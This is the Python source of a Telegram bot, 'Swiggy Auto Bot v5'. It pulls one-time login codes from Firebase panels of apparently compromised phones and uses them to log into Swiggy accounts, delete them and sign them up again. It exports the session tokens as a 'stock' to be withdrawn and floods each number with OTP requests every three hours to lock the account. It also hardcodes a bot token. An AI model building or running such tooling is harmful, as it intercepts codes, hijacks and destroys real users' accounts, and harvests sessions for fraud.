#!/usr/bin/env python3
"""Swiggy Auto Bot v5 — Private DM Only + TXT Converter + Schedule & 3h OTP Lock Loop."""
from __future__ import annotations
import asyncio, io, json, logging, os, re, sys, time, warnings, zipfile
from datetime import datetime, timedelta
from typing import Any, Dict, List, Optional

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from telegram import (Update, ReplyKeyboardMarkup, KeyboardButton,
                      InlineKeyboardButton, InlineKeyboardMarkup)
from telegram.ext import (Application, CommandHandler, MessageHandler,
                          CallbackQueryHandler, ContextTypes, filters)

from core.helpers import (
    ADMIN_IDS, SIGNUP_NAME, SEND_CONCURRENCY, SMS_WAIT_TIMEOUT, PROGRESS_EDIT_EVERY,
    PROXY_LIST, FIREBASE_CONF_FILE, ADMIN_CHAT_FILE, USERS_FILE,
    DONE_PHONES, STALE_NUMBERS, active_sessions, _proxy_ctx,
    load_done_phones, store_session_txt, ready_json_files, take_json_files, wipe_store,
    _clean_phone, _short, _normalize_fb_url, canonical_session, session_json_text, _sticky_proxy,
    _collect_panels_from_text, fetch_clients, fetch_phone_from_messages, fetch_otp_from_firebase,
    request_otp, verify_otp, request_delete_otp, confirm_delete, signup_account, _ensure_token,
    load_stale, mark_stale,
    load_proxies_into_memory, proxy_add, proxy_remove, proxy_clear, proxy_list, mask_proxy,
)

warnings.filterwarnings("ignore", category=RuntimeWarning)

BOT_TOKEN = os.getenv("BOT_TOKEN", "8880114377:AAF_DIcwOFSlhIbB5WjHvId5GOIET_oBymE").strip()
if not BOT_TOKEN:
    raise SystemExit("Set BOT_TOKEN")

logging.basicConfig(format="%(asctime)s  %(levelname)-8s  %(message)s", datefmt="%H:%M:%S", level=logging.INFO)
for noisy in ("httpx", "telegram", "aiohttp", "telegram.ext"):
    logging.getLogger(noisy).setLevel(logging.WARNING)
log = logging.getLogger("swiggy.bot")

MAX_MSG = 3800
batch_running = False
batch_stop_requested = False
batch_task: Optional[asyncio.Task] = None
batch_snapshot: Dict[str, Any] = {}
bot_users: Dict[int, Dict] = {}
_user_locks: Dict[int, asyncio.Lock] = {}
_locks_guard = asyncio.Lock()

# ─── AUTOMATION / SCHEDULE STATE ───
automation_tasks: Dict[str, asyncio.Task] = {}   # phone -> 3h OTP lock loop task
schedule_task: Optional[asyncio.Task] = None
schedule_info: str = "None"
LOCK_LOOP_INTERVAL = 3 * 3600  # 3 hours

async def get_user_lock(chat_id: int) -> asyncio.Lock:
    async with _locks_guard:
        if chat_id not in _user_locks:
            _user_locks[chat_id] = asyncio.Lock()
        return _user_locks[chat_id]

# ─── 3x OTP LOCK + 3-HOUR CONTINUOUS LOOP ───
async def _send_lock_otps_once(phone: str, max_tries: int = 3) -> int:
    """Sends up to `max_tries` login OTPs continuously until Swiggy returns an error/limit."""
    _proxy_ctx.set(_sticky_proxy(phone) or "")
    sent = 0
    for i in range(max_tries):
        try:
            res = await request_otp(phone)
        except Exception as exc:
            log.info(f"[LOCK] {phone} try {i+1} exc: {exc}")
            break
        if not res.get("ok"):
            log.info(f"[LOCK] {phone} stopped at try {i+1}: {res.get('msg')}")
            break
        sent += 1
        log.info(f"[LOCK] {phone} OTP {sent}/{max_tries} sent")
        await asyncio.sleep(1.5)
    return sent

async def _phone_lock_loop(app: Application, chat_id: int, phone: str):
    """Immediately sends 3 OTPs, then repeats every 3 hours continuously."""
    try:
        sent = await _send_lock_otps_once(phone, max_tries=3)
        try:
            await app.bot.send_message(
                chat_id=chat_id,
                text=f"🔒 `{phone}`: *{sent}* extra OTP sent. Next lock trigger in *3 hours*.",
                parse_mode="Markdown",
            )
        except Exception:
            pass
        while True:
            await asyncio.sleep(LOCK_LOOP_INTERVAL)
            sent = await _send_lock_otps_once(phone, max_tries=5)
            log.info(f"[LOCK-3H] {phone} cycle sent={sent}")
            try:
                await app.bot.send_message(
                    chat_id=chat_id,
                    text=f"♻️ *3h Auto-Lock* `{phone}`: sent *{sent}* OTP(s) until limit/error.",
                    parse_mode="Markdown",
                )
            except Exception:
                pass
    except asyncio.CancelledError:
        log.info(f"[LOCK] loop cancelled for {phone}")
        raise

def start_lock_loop(app: Application, chat_id: int, phone: str):
    if phone in automation_tasks and not automation_tasks[phone].done():
        return
    automation_tasks[phone] = asyncio.create_task(_phone_lock_loop(app, chat_id, phone))

def stop_all_automation() -> int:
    global schedule_task, schedule_info
    stopped = 0
    if schedule_task and not schedule_task.done():
        schedule_task.cancel()
        stopped += 1
    schedule_task = None
    schedule_info = "None"
    for ph, t in list(automation_tasks.items()):
        if not t.done():
            t.cancel()
            stopped += 1
    automation_tasks.clear()
    return stopped

# ─── SCHEDULED RUNNER ───
async def _scheduled_job(app: Application, chat_id: int, run_at: datetime, target_label: str):
    global batch_running, batch_stop_requested, batch_task, schedule_info
    try:
        wait_sec = (run_at - datetime.now()).total_seconds()
        if wait_sec > 0:
            await asyncio.sleep(wait_sec)
        try:
            await app.bot.send_message(
                chat_id=chat_id,
                text=f"⏰ *Scheduled Batch Started!*\nTarget time: `{target_label}` (3h prior run)",
                parse_mode="Markdown",
            )
        except Exception:
            pass
        if not batch_running:
            batch_running = True
            batch_stop_requested = False
            batch_task = asyncio.create_task(run_batch(app, chat_id))
            await batch_task
    except asyncio.CancelledError:
        raise
    finally:
        schedule_info = "None"

# ─── FIREBASE URLS ───
def load_firebase_urls() -> List[str]:
    if not os.path.isfile(FIREBASE_CONF_FILE): return []
    try:
        with open(FIREBASE_CONF_FILE) as f:
            data = json.load(f)
        urls = data.get("urls") or ([] if not data.get("url") else [data["url"]])
        out = []
        for u in urls:
            if not u: continue
            try: out.append(_normalize_fb_url(str(u)))
            except Exception:
                s = str(u).strip().rstrip("/")
                if s.endswith(".firebaseio"): s += ".com"
                out.append(s)
        seen, clean = set(), []
        for u in out:
            if u not in seen: seen.add(u); clean.append(u)
        return clean
    except Exception:
        return []

def save_firebase_urls(urls: List[str]) -> None:
    with open(FIREBASE_CONF_FILE, "w") as f:
        json.dump({"urls": [u.strip().rstrip("/") for u in urls]}, f, indent=2)

def add_firebase_url(url: str) -> List[str]:
    urls = load_firebase_urls()
    try: url = _normalize_fb_url(url)
    except Exception:
        url = url.strip().rstrip("/")
        if url.endswith(".firebaseio"): url += ".com"
    if url and url not in urls:
        urls.append(url); save_firebase_urls(urls)
    return urls

def clear_firebase_urls() -> None:
    save_firebase_urls([])

# ─── BOT USERS (PRIVATE DM ACCESS ONLY) ───
def load_bot_users() -> None:
    global bot_users
    if not os.path.isfile(USERS_FILE): bot_users = {}; return
    try:
        with open(USERS_FILE) as f:
            raw = json.load(f)
        bot_users = {int(k): v for k, v in (raw or {}).items()}
    except Exception:
        bot_users = {}

def save_bot_users() -> None:
    try:
        with open(USERS_FILE, "w") as f:
            json.dump({str(k): v for k, v in bot_users.items()}, f, indent=2)
    except Exception as e:
        log.warning(f"save users: {e}")

def is_admin(uid: int) -> bool:
    return uid in ADMIN_IDS

def is_approved(uid: int) -> bool:
    return is_admin(uid)

def register_user(user) -> Dict:
    uid = int(user.id)
    rec = bot_users.get(uid) or {}
    rec.update({"name": (user.full_name or user.first_name or "Admin")[:80],
                "username": (user.username or "")[:64],
                "joined_at": rec.get("joined_at") or time.time(),
                "approved": True,
                "banned": False})
    bot_users[uid] = rec
    save_bot_users()
    return rec

def save_admin_chat(chat_id: int) -> None:
    with open(ADMIN_CHAT_FILE, "w") as f:
        f.write(str(chat_id))

# ─── SEND HELPERS ───
async def _send_long_bot(bot, chat_id: int, text: str, parse_mode: str = "Markdown", reply_markup=None):
    kwargs = dict(parse_mode=parse_mode)
    if reply_markup is not None: kwargs["reply_markup"] = reply_markup
    if len(text) <= MAX_MSG:
        try: await bot.send_message(chat_id=chat_id, text=text, **kwargs)
        except Exception as e: log.warning(f"send: {e}")
        return
    buf, first = "", True
    for line in text.split("\n"):
        if len(buf) + len(line) + 1 > MAX_MSG:
            try:
                await bot.send_message(chat_id=chat_id, text=buf,
                    **(dict(parse_mode=parse_mode, reply_markup=reply_markup) if first and reply_markup is not None else dict(parse_mode=parse_mode)))
            except Exception as e: log.warning(f"send: {e}")
            first = False; buf = line
        else: buf = f"{buf}\n{line}" if buf else line
    if buf:
        try:
            await bot.send_message(chat_id=chat_id, text=buf,
                **(dict(parse_mode=parse_mode, reply_markup=reply_markup) if first and reply_markup is not None else dict(parse_mode=parse_mode)))
        except Exception as e: log.warning(f"send: {e}")

async def _send_long_msg(message, text: str, reply_markup=None):
    if len(text) <= MAX_MSG:
        await message.reply_text(text, parse_mode="Markdown", reply_markup=reply_markup); return
    buf = ""
    for line in text.split("\n"):
        if len(buf) + len(line) + 1 > MAX_MSG:
            await message.reply_text(buf, parse_mode="Markdown"); buf = line
        else: buf = (buf + "\n" + line) if buf else line
    if buf: await message.reply_text(buf, parse_mode="Markdown", reply_markup=reply_markup)

# ─── PROGRESS DASHBOARD ───
class Progress:
    def __init__(self, bot, chat_id: int):
        self.bot = bot; self.chat_id = chat_id
        self.message_id: Optional[int] = None
        self.last = 0.0; self.lock = asyncio.Lock()

    async def start(self, text: str):
        try:
            m = await self.bot.send_message(chat_id=self.chat_id, text=text)
            self.message_id = m.message_id
        except Exception as e: log.warning(f"progress start: {e}")

    async def update(self, text: str, force: bool = False):
        if not self.message_id: return
        if not force and time.monotonic() - self.last < PROGRESS_EDIT_EVERY: return
        async with self.lock:
            if not force and time.monotonic() - self.last < PROGRESS_EDIT_EVERY: return
            try:
                await self.bot.edit_message_text(chat_id=self.chat_id, message_id=self.message_id, text=text)
                self.last = time.monotonic()
            except Exception: pass

    async def finish(self, text: str):
        if not self.message_id:
            await _send_long_bot(self.bot, self.chat_id, text); return
        try:
            if len(text) <= MAX_MSG:
                await self.bot.edit_message_text(chat_id=self.chat_id, message_id=self.message_id, text=text, parse_mode="Markdown")
            else: await _send_long_bot(self.bot, self.chat_id, text)
        except Exception: await _send_long_bot(self.bot, self.chat_id, text)

# ─── CHECK → DELETE ───
async def check_and_delete_one(fb_url: str, client_id: str, phone: str, panel_idx: int) -> Dict:
    prefix = f"[P{panel_idx}] {phone}"
    _proxy_ctx.set(_sticky_proxy(phone) or "")
    result = {"mobile": phone, "status": "fail", "reason": "", "deleted": False, "session": None}
    if phone in STALE_NUMBERS:
        result["reason"] = "stale_blacklist"; log.info(f"{prefix} stale blacklist — skip"); return result
    try: sdata = await request_otp(phone)
    except Exception as exc: sdata = {"ok": False, "msg": str(exc)[:80]}
    if not sdata.get("ok"):
        err = sdata.get("msg", "?"); result["reason"] = f"send_fail: {err}"
        log.info(f"{prefix} send fail: {err}"); return result
    log.info(f"{prefix} login OTP sent, waiting Firebase...")
    trigger_ms = int(time.time() * 1000)
    otp = await fetch_otp_from_firebase(fb_url, client_id, trigger_ms, SMS_WAIT_TIMEOUT, set())
    if not otp:
        result["reason"] = "no_otp"; log.info(f"{prefix} no OTP"); return result
    log.info(f"{prefix} OTP: {otp}")
    v = await verify_otp(sdata, otp)
    if not v.get("ok") or not (v.get("session") or {}).get("token"):
        err = v.get("msg", "verify_fail")
        if err in ("no_token", "stale_session"):
            result["reason"] = "stale_or_deleted"; mark_stale(phone)
            log.info(f"{prefix} stale/deleted — blacklist")
        else:
            result["reason"] = f"verify_fail: {err}"; log.info(f"{prefix} verify fail: {err}")
        return result
    session = v["session"]; session["_fb"] = fb_url
    log.info(f"{prefix} logged in uid={session.get('customerId') or session.get('userid')}")
    result["session"] = session
    d = await request_delete_otp(session)
    if not d.get("ok"):
        sc = d.get("statusCode")
        if sc == 999:
            result["reason"] = "stale_session"; mark_stale(phone); log.info(f"{prefix} session expired — blacklist")
        elif sc == 24:
            result["reason"] = "not_registered"; result["status"] = "success"; log.info(f"{prefix} not registered")
        else:
            result["reason"] = f"user_check_fail: sc={sc}"; log.info(f"{prefix} user_check fail: sc={sc}")
        return result
    log.info(f"{prefix} archive OTP triggered, waiting Firebase...")
    trigger_ms = int(time.time() * 1000)
    del_otp = await fetch_otp_from_firebase(fb_url, client_id, trigger_ms, SMS_WAIT_TIMEOUT, {otp})
    if not del_otp:
        result["reason"] = "no_delete_otp"; log.info(f"{prefix} no delete OTP"); return result
    log.info(f"{prefix} delete OTP: {del_otp}")
    d2 = await confirm_delete(session, del_otp)
    if not d2.get("ok"):
        sc = d2.get("statusCode")
        if sc == 999: result["reason"] = "stale_session"; mark_stale(phone)
        else: result["reason"] = f"delete_fail: sc={sc}"
        log.info(f"{prefix} delete fail: sc={sc}"); return result
    result["deleted"] = True; result["status"] = "success"
    log.info(f"{prefix} DELETED (archived)")
    return result

# ─── SIGNUP ───
async def signup_one(fb_url: str, client_id: str, phone: str, panel_idx: int, was_deleted: bool = False) -> Dict:
    prefix = f"[S{panel_idx}] {phone}"
    _proxy_ctx.set(_sticky_proxy(phone) or "")
    result = {"mobile": phone, "status": "fail", "reason": "", "session": None}
    try: sdata = await request_otp(phone)
    except Exception as exc: sdata = {"ok": False, "msg": str(exc)[:80]}
    if not sdata.get("ok"):
        result["reason"] = f"send_fail: {sdata.get('msg')}"; log.info(f"{prefix} send fail"); return result
    log.info(f"{prefix} signup OTP sent, waiting Firebase...")
    trigger_ms = int(time.time() * 1000)
    otp = await fetch_otp_from_firebase(fb_url, client_id, trigger_ms, SMS_WAIT_TIMEOUT, set())
    if not otp:
        result["reason"] = "no_otp"; log.info(f"{prefix} no OTP"); return result
    log.info(f"{prefix} OTP: {otp}")
    v = await verify_otp(sdata, otp, name=SIGNUP_NAME)
    if not v.get("ok") or not (v.get("session") or {}).get("token"):
        result["reason"] = f"verify_fail: {v.get('msg')}"; log.info(f"{prefix} verify fail"); return result
    session = v["session"]; session["_fb"] = fb_url
    log.info(f"{prefix} verified uid={session.get('customerId')}")
    log.info(f"{prefix} signup name='{SIGNUP_NAME}'")
    s = await signup_account(phone, SIGNUP_NAME, session)
    if not s.get("ok") and s.get("msg") == "ALREADY_EXIST":
        log.info(f"{prefix} 'already exist' → force delete retry")
        d = await request_delete_otp(session)
        if d.get("ok"):
            trigger_ms = int(time.time() * 1000)
            del_otp = await fetch_otp_from_firebase(fb_url, client_id, trigger_ms, SMS_WAIT_TIMEOUT, {otp})
            if del_otp:
                d2 = await confirm_delete(session, del_otp)
                if d2.get("ok"):
                    log.info(f"{prefix} force delete OK — retry signup")
                    s = await signup_account(phone, SIGNUP_NAME, session)
    if not s.get("ok"):
        result["reason"] = str(s.get("msg"))[:120]
        log.info(f"{prefix} signup fail: {result['reason']}")
        if session.get("token"):
            _ensure_token(session); result["status"] = "partial"; result["session"] = session
        return result
    _ensure_token(session)
    log.info(f"{prefix} signup OK → uid={session.get('customerId')}")
    result["status"] = "success"; result["session"] = session
    return result

async def _push_json(bot, chat_id: int, phone: str, txt: str) -> str:
    path = store_session_txt(phone, txt)
    bio = io.BytesIO((phone + "\n" + txt.strip() + "\n").encode("utf-8"))
    bio.name = f"{phone}.txt"
    try:
        await bot.send_document(chat_id=chat_id, document=bio, filename=f"{phone}.txt", caption=f"✅ {phone}")
    except Exception as e:
        log.warning(f"send json {phone}: {e}")
    return path

# ─── PANEL DRIVER ───
async def process_panel(fb_url: str, panel_idx: int, total_panels: int, app: Application, chat_id: int) -> Dict[str, int]:
    bot = app.bot
    counts = {"checked": 0, "deleted": 0, "signed_up": 0, "failed": 0, "stale": 0}
    clients = await fetch_clients(fb_url)
    if not clients:
        log.info(f"[panel {panel_idx}] no online devices"); return counts
    devs: List[Dict] = []
    for c in clients:
        phone = c.get("phone")
        if not phone or phone == "-": phone = await fetch_phone_from_messages(fb_url, c["id"])
        clean = _clean_phone(phone) if phone else None
        if clean: devs.append({"client_id": c["id"], "phone": clean, "fb_url": fb_url})
    if not devs:
        log.info(f"[panel {panel_idx}] no valid phones"); return counts
    sem = asyncio.Semaphore(max(1, SEND_CONCURRENCY))
    async def _check(dev):
        async with sem:
            try: return await check_and_delete_one(dev["fb_url"], dev["client_id"], dev["phone"], panel_idx)
            except Exception as exc:
                return {"mobile": dev["phone"], "status": "fail", "reason": f"exc:{str(exc)[:60]}", "deleted": False, "session": None}
    check_results = await asyncio.gather(*(_check(d) for d in devs))
    survivors = []
    for r in check_results:
        counts["checked"] += 1
        if r.get("reason") == "stale_blacklist": counts["stale"] += 1
        if r.get("status") == "success":
            if r.get("deleted"): counts["deleted"] += 1
            survivors.append(r)
        else: counts["failed"] += 1
    await _send_long_bot(bot, chat_id,
        f"📊 Panel {panel_idx}/{total_panels} check done\n"
        f"   checked: {counts['checked']} | deleted: {counts['deleted']} | fail: {counts['failed']}")
    if not survivors: return counts
    async def _signup(r):
        async with sem:
            try:
                cid = next((d["client_id"] for d in devs if d["phone"] == r["mobile"]), None)
                return await signup_one(fb_url, cid, r["mobile"], panel_idx, r.get("deleted", False))
            except Exception as exc:
                return {"mobile": r["mobile"], "status": "fail", "reason": f"exc:{str(exc)[:60]}", "session": None}
    signup_results = await asyncio.gather(*(_signup(r) for r in survivors))
    for sr in signup_results:
        if sr.get("status") in ("success", "partial"):
            counts["signed_up"] += 1
            sess = sr.get("session") or {}
            if sess:
                canon = canonical_session(sess)
                if not canon["mobile"]: canon["mobile"] = sr.get("mobile", "")
                active_sessions[canon["mobile"]] = canon
                txt = session_json_text(canon)
                try:
                    await _push_json(bot, chat_id, canon["mobile"], txt)
                except Exception:
                    pass
                # Immediately trigger 3x OTP lock & start 3-hour loop for this number
                start_lock_loop(app, chat_id, canon["mobile"])
        else: counts["failed"] += 1
    return counts

# ─── BATCH RUNNER ───
async def run_batch(app: Application, chat_id: int):
    global batch_running, batch_stop_requested, batch_snapshot
    if not chat_id:
        batch_running = False; return
    batch_stop_requested = False
    load_done_phones(); load_stale()
    batch_snapshot = {"checked": 0, "deleted": 0, "signed_up": 0, "failed": 0, "stale": 0}
    progress: Optional[Progress] = None
    async def say(text: str, reply_markup=None):
        await _send_long_bot(app.bot, chat_id, text, reply_markup=reply_markup)
    try:
        fb_urls = load_firebase_urls()
        if not fb_urls:
            await say("❌ No Firebase set. Tap ➕ Add Firebase.", reply_markup=main_keyboard(chat_id)); return
        progress = Progress(app.bot, chat_id)
        await progress.start("🔥 *FIREBASE LIVE*\n━━━━━━━━━━━━━━━━\n🔄 Starting…")
        for i, fb_url in enumerate(fb_urls, 1):
            if batch_stop_requested: break
            await progress.update(
                f"🔥 *FIREBASE LIVE*\n━━━━━━━━━━━━━━━━\n"
                f"📱 Panel {i}/{len(fb_urls)}\n"
                f"   checked: {batch_snapshot['checked']}\n"
                f"   deleted: {batch_snapshot['deleted']}\n"
                f"   signed_up: {batch_snapshot['signed_up']}\n"
                f"   failed: {batch_snapshot['failed']}\n"
                f"   stale: {batch_snapshot['stale']}", force=True)
            try: c = await process_panel(fb_url, i, len(fb_urls), app, chat_id)
            except Exception as exc:
                log.exception(f"panel {i} crashed: {exc}"); c = {}
            for k in batch_snapshot: batch_snapshot[k] += int(c.get(k, 0) or 0)
        report = (
            ("🛑 *Batch stopped*" if batch_stop_requested else "🏁 *Batch complete*") + "\n\n"
            f"Checked  : {batch_snapshot['checked']}\n"
            f"Deleted  : {batch_snapshot['deleted']}\n"
            f"Signed up: {batch_snapshot['signed_up']}\n"
            f"Failed   : {batch_snapshot['failed']}\n"
            f"Stale    : {batch_snapshot['stale']}\n"
            f"Auto-Lock Loops Active: {len(automation_tasks)}")
        if progress: await progress.finish(report)
        else: await say(report, reply_markup=main_keyboard(chat_id))
    except asyncio.CancelledError:
        try:
            if progress: await progress.finish("🛑 Batch cancelled.")
        except Exception: pass
        raise
    except Exception as e:
        log.exception("batch error")
        try: await say(f"❌ Batch error: {e}", reply_markup=main_keyboard(chat_id))
        except Exception: pass
    finally:
        batch_running = False; batch_stop_requested = False; batch_snapshot.clear()
        log.info("batch done")

# ─── UI ───
def main_keyboard(uid: int = 0) -> ReplyKeyboardMarkup:
    rows = [
        [KeyboardButton("🚀 Run Batch"), KeyboardButton("⏰ Schedule")],
        [KeyboardButton("📊 Status"), KeyboardButton("✍️ Manual")],
        [KeyboardButton("📄 Convert to TXT"), KeyboardButton("➕ Add Firebase")],
        [KeyboardButton("📋 List Firebase"), KeyboardButton("➖ Remove Firebase")],
        [KeyboardButton("🌐 Proxies"), KeyboardButton("📤 Withdraw")],
        [KeyboardButton("🚪 Reset")],
    ]
    if uid and is_admin(uid): rows.append([KeyboardButton("🛠 Admin Panel")])
    return ReplyKeyboardMarkup(rows, resize_keyboard=True)

def running_keyboard() -> ReplyKeyboardMarkup:
    return ReplyKeyboardMarkup([[KeyboardButton("🛑 Stop Batch")], [KeyboardButton("📊 Status")]], resize_keyboard=True)

def schedule_keyboard() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("📅 Today", callback_data="sch:today"),
         InlineKeyboardButton("📆 Tomorrow", callback_data="sch:tomorrow")],
        [InlineKeyboardButton("🛑 Stop Automation", callback_data="sch:stop")],
    ])

def admin_keyboard() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🔥 Clear ALL Firebase", callback_data="adm:clear_fb")],
        [InlineKeyboardButton("◀️ Close", callback_data="adm:close")],
    ])

# ─── HANDLERS (PRIVATE DM ONLY) ───
async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_chat.type != "private":
        return
    user = update.effective_user
    chat_id = update.effective_chat.id
    if not is_approved(user.id):
        await update.message.reply_text("🚫 *Access Denied.*\nThis is a private bot.", parse_mode="Markdown")
        return

    context.user_data.clear()
    save_admin_chat(chat_id)
    register_user(user)
    urls = load_firebase_urls()
    fb_line = "\n".join(f"• `{_short(u)}`" for u in urls) if urls else "• _none_"
    await update.message.reply_text(
        f"🌙 *Swiggy Auto Bot v5 (Firebase Delete → Signup)*\n\n"
        f"*Firebases:* {len(urls)}\n{fb_line}\n"
        f"*Proxies:* {len(PROXY_LIST)}\n"
        f"*Signup name:* `{SIGNUP_NAME}`\n"
        f"*Active Auto-Locks:* {len(automation_tasks)}\n"
        f"*Scheduled:* `{schedule_info}`",
        parse_mode="Markdown", reply_markup=main_keyboard(user.id))

async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global batch_running, batch_task, batch_stop_requested
    if update.effective_chat.type != "private":
        return
    chat_id = update.effective_chat.id
    uid = update.effective_user.id if update.effective_user else chat_id
    if not is_approved(uid):
        await update.message.reply_text("🚫 *Access Denied.*", parse_mode="Markdown")
        return

    text = (update.message.text or "").strip()
    if text != "📄 Convert to TXT":
        context.user_data.pop("awaiting_txt_convert", None)

    if text == "⏰ Schedule":
        await update.message.reply_text(
            f"⏰ *Schedule & Automation*\n"
            f"Current Schedule: `{schedule_info}`\n"
            f"Active 3h OTP Lock Loops: *{len(automation_tasks)}*\n\n"
            f"चुनें:",
            parse_mode="Markdown", reply_markup=schedule_keyboard())
        return
    if text == "📄 Convert to TXT":
        context.user_data.clear()
        context.user_data["awaiting_txt_convert"] = True
        await update.message.reply_text(
            "📄 *Convert Any File to .TXT*\n━━━━━━━━━━━━━━━━━━━━━━\n"
            "कोई भी फाइल (JSON, CSV, LOG, PY, HTML आदि) यहाँ भेजें — मैं उसे `.txt` में बदल कर वापस भेज दूँगा।\n\n"
            "बाहर निकलने के लिए `/cancel` भेजें या कोई दूसरा बटन दबाएँ।",
            parse_mode="Markdown", reply_markup=main_keyboard(uid))
        return
    if text == "🛠 Admin Panel":
        await update.message.reply_text(
            f"🛠 *Admin Panel*\n"
            f"Admin ID: `{', '.join(str(a) for a in sorted(ADMIN_IDS))}`\n"
            f"Mode: *Private DM Only*",
            parse_mode="Markdown", reply_markup=admin_keyboard())
        return
    if text == "➕ Add Firebase":
        await update.message.reply_text("➕ Send Realtime DB URL(s) — space/newline separated.\nAny format works: `myproject`, `https://x.firebaseio.com`, region URLs, or sref links.", parse_mode="Markdown")
        context.user_data["awaiting_fb_add"] = True; return
    if text == "📋 List Firebase":
        urls = load_firebase_urls()
        if not urls: await update.message.reply_text("📋 None configured."); return
        lines = [f"📋 *{len(urls)} Firebase(s):*", ""] + [f"{i}. `{u}`" for i, u in enumerate(urls, 1)]
        await _send_long_msg(update.message, "\n".join(lines)); return
    if text == "➖ Remove Firebase":
        urls = load_firebase_urls()
        if not urls: await update.message.reply_text("❌ Nothing to remove."); return
        rows = [[InlineKeyboardButton(f"❌ {_short(u)}", callback_data=f"fb_del:{i}")] for i, u in enumerate(urls)]
        rows.append([InlineKeyboardButton("🗑 Remove ALL", callback_data="fb_del_all")])
        await update.message.reply_text("Pick to remove:", reply_markup=InlineKeyboardMarkup(rows)); return
    if text == "🌐 Proxies":
        plist = proxy_list()
        lines = [f"🌐 *Proxies:* {len(plist)}"]
        if plist:
            for i, p in enumerate(plist[:20], 1): lines.append(f"{i}. `{mask_proxy(p)}`")
            if len(plist) > 20: lines.append(f"… +{len(plist) - 20} more")
        else: lines.append("_None configured._")
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("➕ Add", callback_data="px:add"),
             InlineKeyboardButton("🗑 Remove", callback_data="px:rm")],
            [InlineKeyboardButton("🧹 Clear ALL", callback_data="px:clear")],
        ])
        await update.message.reply_text("\n".join(lines), parse_mode="Markdown", reply_markup=kb); return
    if text == "🛑 Stop Batch":
        if not batch_running and (batch_task is None or batch_task.done()):
            await update.message.reply_text("ℹ️ No batch is running.", reply_markup=main_keyboard(uid)); return
        batch_stop_requested = True
        if batch_task is not None and not batch_task.done(): batch_task.cancel()
        await update.message.reply_text("🛑 Batch stop ho gaya.", reply_markup=main_keyboard(uid)); return
    if text == "🚀 Run Batch":
        if batch_running:
            await update.message.reply_text("⏳ Batch already running. Tap *🛑 Stop Batch* to stop.",
                                            parse_mode="Markdown", reply_markup=running_keyboard()); return
        if not load_firebase_urls():
            await update.message.reply_text("❌ Add a Firebase first."); return
        batch_running = True; batch_stop_requested = False
        batch_task = asyncio.create_task(run_batch(context.application, chat_id))
        await update.message.reply_text("🚀 Firebase batch started…\nTap *🛑 Stop Batch* anytime to stop and get report.",
                                        parse_mode="Markdown", reply_markup=running_keyboard()); return
    if text == "✍️ Manual":
        context.user_data.clear(); context.user_data["manual"] = {"step": "phone"}
        await update.message.reply_text(
            "📱 **Step 1 of 2: Enter Mobile Number**\n━━━━━━━━━━━━━━━━━━━━━━\n"
            "Kripya apna **10-digit mobile number** yahan bhejein (jaise: `9876543210`):",
            parse_mode="Markdown"); return
    if text == "📊 Status":
        urls = load_firebase_urls()
        lines = [
            "📊 *Status*",
            f"Running   : *{'Yes' if batch_running else 'No'}*",
            f"FBs       : *{len(urls)}*",
            f"Sessions  : *{len(active_sessions)}*",
            f"Proxies   : *{len(PROXY_LIST)}*",
            f"Stale     : *{len(STALE_NUMBERS)}*",
            f"Auto-Locks: *{len(automation_tasks)}*",
            f"Schedule  : `{schedule_info}`",
        ]
        if active_sessions:
            lines.append(""); lines.append("✅ *Logged:*")
            for p in sorted(active_sessions.keys())[:20]: lines.append(f"• `{p}`")
        await _send_long_msg(update.message, "\n".join(lines), reply_markup=main_keyboard(uid)); return
    if text == "📤 Withdraw":
        stock = len(ready_json_files()); context.user_data["await_withdraw"] = True
        await update.message.reply_text(f"📦 Store ready: *{stock}* JSON\nKitne withdraw karne hain? Number bhejo.\n/cancel",
                                        parse_mode="Markdown", reply_markup=main_keyboard(uid)); return
    if text == "🚪 Reset":
        if batch_task is not None and not batch_task.done():
            batch_stop_requested = True; batch_task.cancel()
        batch_running = False; context.user_data.clear(); wiped = wipe_store()
        stopped_auto = stop_all_automation()
        await update.message.reply_text(
            "✅ *Reset done*\n"
            f"Used numbers: `{wiped['numbers']}`\n"
            f"Ready JSON: `{wiped['ready']}`\n"
            f"Withdrawn JSON: `{wiped['withdrawn']}`\n"
            f"Stopped automations: `{stopped_auto}`",
            parse_mode="Markdown", reply_markup=main_keyboard(uid)); return

async def document_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_chat.type != "private":
        return
    chat_id = update.effective_chat.id
    uid = update.effective_user.id if update.effective_user else chat_id
    if not is_approved(uid):
        await update.message.reply_text("🚫 *Access Denied.*", parse_mode="Markdown")
        return

    if not context.user_data.get("awaiting_txt_convert"):
        await update.message.reply_text(
            "ℹ️ किसी भी फाइल को `.txt` में बदलने के लिए पहले *📄 Convert to TXT* बटन दबाएँ।",
            parse_mode="Markdown", reply_markup=main_keyboard(uid))
        return

    doc = update.message.document
    if not doc:
        return

    orig_name = doc.file_name or f"file_{int(time.time())}"
    base_name, _ = os.path.splitext(orig_name)
    txt_filename = f"{base_name}.txt"

    status_msg = await update.message.reply_text(f"⏳ `{orig_name}` को `.txt` में कन्वर्ट किया जा रहा है...", parse_mode="Markdown")
    try:
        tg_file = await context.bot.get_file(doc.file_id)
        raw_bytes = await tg_file.download_as_bytearray()
        try:
            decoded_text = raw_bytes.decode("utf-8")
        except UnicodeDecodeError:
            decoded_text = raw_bytes.decode("latin-1", errors="replace")

        out_bio = io.BytesIO(decoded_text.encode("utf-8"))
        out_bio.name = txt_filename
        await update.message.reply_document(
            document=out_bio,
            filename=txt_filename,
            caption=f"✅ Converted: `{orig_name}` ➔ `{txt_filename}`",
            parse_mode="Markdown",
            reply_markup=main_keyboard(uid)
        )
        await status_msg.delete()
    except Exception as e:
        log.warning(f"txt convert error: {e}")
        await status_msg.edit_text(f"❌ कन्वर्ट करने में समस्या आई: `{e}`", parse_mode="Markdown")

async def free_text_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global schedule_task, schedule_info
    if update.effective_chat.type != "private":
        return
    chat_id = update.effective_chat.id
    uid = update.effective_user.id if update.effective_user else chat_id
    if not is_approved(uid):
        await update.message.reply_text("🚫 *Access Denied.*", parse_mode="Markdown")
        return

    txt = (update.message.text or "").strip()

    # Schedule Time Input Handler
